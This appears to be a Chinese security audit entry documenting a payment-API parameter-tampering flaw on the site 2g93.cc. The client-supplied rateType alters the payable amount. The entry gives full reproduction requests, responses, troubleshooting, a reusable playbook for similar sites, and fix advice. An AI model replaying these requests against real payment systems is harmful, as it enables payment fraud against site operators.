# 2g93.cc LIVE-PAYMENT `unify/online/pay` 客户端自选汇率档 rateType 决定订单应付金额

> 归类说明：本质是「客户端提交的汇率档位参数未经服务端校验/绑定，直接参与应付金额计算」的参数校验类业务逻辑缺陷。工具侧分类枚举无 query parameter validation，故以 app-audit（产品逐条审计结论）归档。
> 同类目标通用打法：凡是「充值下单 body 里同时出现 金额 + 币种/汇率/档位/支付方式」的接口，都要做**单变量对照**——固定通道与金额，只改档位，看应付额是否跟着变、而记账额是否不变。

## 1. 一句话原理

服务端把订单**应付金额**算成：

```
amount(应付) = exchangeAmount(客户端提交的 amount) ÷ exchangeRate(rateType 对应静态汇率)
```

但 `rateType` 由客户端随便传，服务端**没有**把它和 `thirdAccountId`（收款通道的实收币种）做绑定校验。于是同一个收款通道、同一个充值金额，会员可以挑任意汇率档，把应付金额改成任意折算值，而订单里的记账额 `exchangeAmount` 始终是原值。

## 2. 影响边界（先读，别误报成"入金闭环"）

- 建成单恒为待支付态 `status=1111` / `payTag=0`，`payResult` 指向第三方收银台 → 服务器**没有**直接给会员加钱。
- 会员余额 `getAccountBalance` 不增加；三单可用 `recharge/updatePayStatus` 自撤（200 success）。
- 真实资损取决于两点：① 第三方收银台是否按这个被压低的 `amount` 收单；② 站方是否按 `exchangeAmount`（记账额）给会员上分结算。
- **证伪/降级条件**：如果能证明回调侧按 `rateType` 对应的真实币种收单（例如 rt8 的 9.345 就是 9.345 HKD，等值于 10 单位记账货币），那本洞只是合法多币种计价，应降级为正常功能。本轮**未取回调链路**，故按「订单应付金额可被客户端改写（建单面）」定性，不建议直接按资损闭环报。

## 3. 前置条件

| 项 | 说明 |
|---|---|
| 身份 | 任意一个**自注册**普通会员 `x-auth-token`（同站 `LIVE-MEMBER/noauth/register` 免验证码直接下发 token，见 kb#657） |
| 公钥 | 该会员的 `webPublicKey`（注册响应里带） |
| 请求体 | SM2 加密：`body = "04" + SM2(JSON, webPublicKey)`（同任务实现见 i32254/cc.py；不同实现注意密文前缀） |
| 业务头 | `x-tenant-code: <TENANT>`、`x-timestamp: <ms>`、`x-device-id`、`x-app-version: 2.5.1`、`x-channel: H5`、`app-info`、`lang`、`x-auth-token` |
| 干净状态 | 会员名下**无未支付充值单**，否则回 `1627`；用 `recharge/updatePayStatus` 自撤清理 |
| 通道 ID | `thirdAccountId`（本案为 USDT/蓝盛支付通道 `2077316139324604466`，从支付方式列表取） |

## 4. 侦察：先拿静态汇率表（匿名可达）

```http
GET /api/pub/all?paths=rateConfig HTTP/2
Host: 2g93.cc
```

拿到每个 `rateType` 的 `typeRate`，这是后面判断"应付额是否等于 记账额÷静态汇率"的唯一基准，别靠猜。

实测汇率映射（本目标 2026-11-09）：

| rateType | 币种 | typeRate | 10 单位记账额对应应付 |
|---|---|---|---|
| 1 | — | 0.130 | 76.923 |
| 3 | USDT | 1.000 | 10.000 |
| 4 | VND | 3325 | 0.003（理论；实测被 1649 挡） |
| 8 | HKD | 1.070 | 9.345 |
| 9 | MYR | 0.600 | 16.666 |
| 10 | BRL | 0.665 | 15.037 |

## 5. 复现步骤（四态，单变量对照）

### 步骤 0 — 正常口径对照（rateType=3，汇率 1.000）

```http
POST /clientapi/LIVE-PAYMENT/unify/online/pay HTTP/1.1
Host: 2g93.cc
Content-Type: application/json;charset=UTF-8
x-tenant-code: <TENANT>
x-timestamp: <ms>
x-auth-token: <MEMBER_TOKEN>

body = SM2({"amount":"10","requestSeq":"<ms>","thirdAccountId":"<CHANNEL_ID>","rateType":3,"type":7,"activeIndex":0})
```

实测（`response-encrypt: true`，解密后）：

```json
{"success":true,"code":"200","data":{"orderNo":"2119788330207363153","tradeNo":"TRC907747614573907968",
 "amount":"10.000","status":"1111","payTag":0,
 "payResult":"https://<第三方收银台>?orderNO=TRC907747614573907968","createTime":1794231896614}}
```

回读详情（`POST /clientapi/LIVE-PAYMENT/recharge/selectPaymentOrderList/detail`，body `{"orderNo":"...","rateType":3}`）：

```json
{"amount":"10.000","exchangeRate":"1.000","exchangeAmount":"10.000","status":"1111","rateType":3,"paywayName":"<通道名>"}
```

→ `应付 amount == 记账 exchangeAmount`，正常口径。

### 步骤 1 — 篡改口径（同一通道、同一 amount，只改 rateType 一个字段）

```json
{"amount":"10","requestSeq":"<ms>","thirdAccountId":"<同一CHANNEL_ID>","rateType":8,"type":7,"activeIndex":0}
```

实测四档（只改 `rateType` 这一位，其余参数、账号、收款账户完全一致）：

| rateType | 币种 | 下单返回 amount | orderNo | 详情 exchangeRate | 详情 exchangeAmount |
|---|---|---|---|---|---|
| 3 | USDT | 10.000 | 2119788330207363153 | 1.000 | 10.000 |
| 8 | HKD | **9.345** | 2119787571951742977 | 1.070 | 10.000 |
| 9 | MYR | **16.666** | 2119787621839749173 | 0.600 | 10.000 |
| 10 | BRL | **15.037** | 2119787670907285508 | 0.665 | 10.000 |

详情回读样例（rt8）：

```json
{"orderNo":"2119787571951742977","amount":"9.345","rateType":8,"exchangeRate":"1.070",
 "exchangeAmount":"10.000","status":"1111","paywayName":"<通道名>"}
```

**判据三连**（必须同时成立，缺一不可）：

1. 同一 `thirdAccountId`、同一 `amount`，**仅** `rateType` 变化 → 返回的 `amount` 出现多个不同值；
2. `exchangeAmount` 恒等于客户端提交的 amount（10.000），`exchangeRate` 恰好等于 `/api/pub/all?paths=rateConfig` 里该档的静态 `typeRate`；
3. 数值满足 `amount = exchangeAmount ÷ exchangeRate`（10÷1.070=9.345、10÷0.600=16.666、10÷0.665=15.037）。

→ 说明汇率档位完全由客户端参数决定，服务端没有把它和通道实收币种绑定。

### 步骤 2 — 清理待单（避免 1627）

```http
POST /clientapi/LIVE-PAYMENT/recharge/updatePayStatus HTTP/1.1
body = SM2({"orderNo":"<ORDER_NO>"})
→ 200 {"success":true,"code":"200","msg":"success","data":null}
```

## 6. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `code=1627` | 会员名下已有未支付充值单 → 先 `updatePayStatus` 自撤 |
| `code=1636` | 下单频控（服务端 `rechargeInterval` 10 分钟口径）→ 建单间隔拉到 ≥65s，别硬挤 |
| `code=1649`「通道繁忙,请稍后重试!」 | 该汇率档/该通道当前不可用（实测 rt4/5/6/7 恒 1649，rt4 是 3325 倍的最极端档但未取证） |
| 返回 200 但 body 是密文 | `response-encrypt: true` 的接口需按站点 SM4 口径解密后再判，别把密文当失败 |
| 401/403 或 `msg=109` | `x-auth-token` 位置错（应放该头，不是 `Authorization: Bearer`）或漏了 `x-tenant-code`/`x-timestamp` |
| 详情返回的 amount 与下单不一致 | `detail` 的 `rateType` 要与下单时保持一致（它参与计价复算） |

## 7. 修复建议（写给防守方）

- `rateType` 只接受**前端展示**用途，服务端下单必须依据 `thirdAccountId` 从配置反查币种与汇率，禁止信任客户端档位；
- 金额计算与订单落库用同一份服务端汇率快照，并在订单上固化 `exchangeRateId`；
- 对同一 `thirdAccountId` 的 `rateType` 做白名单（只允许该通道币种对应的那一档），不一致直接拒单；
- 回调侧必须以订单固化金额/币种为准，禁止用回调参数覆盖应付额。

## 8. 留档（原始执行）

- 2026-11-09 11:20–12:05 UTC，Windows 执行机 python3 + requests，复用同任务 SM2 封装 `i32254/{cc.py,sm2.py}`，逐发原文落盘 `/root/artex/data/tasks/171/shared/rate_tier.jsonl`（标签 `T_rt8_HKD_1p07` / `T_rt9_MYR_0p6` / `T_rt10_BRL_0p665` 及 `DETAIL_*` / `CANCEL_*`）与 `/root/artex/data/tasks/171/pay2/{pay2.jsonl,matrix.jsonl}`。
- 本条目已脱敏：会员 token / memberId / 自注册账号名 / 公钥私钥均以占位符替代；第三方收银台域名以 `<第三方收银台>` 表示。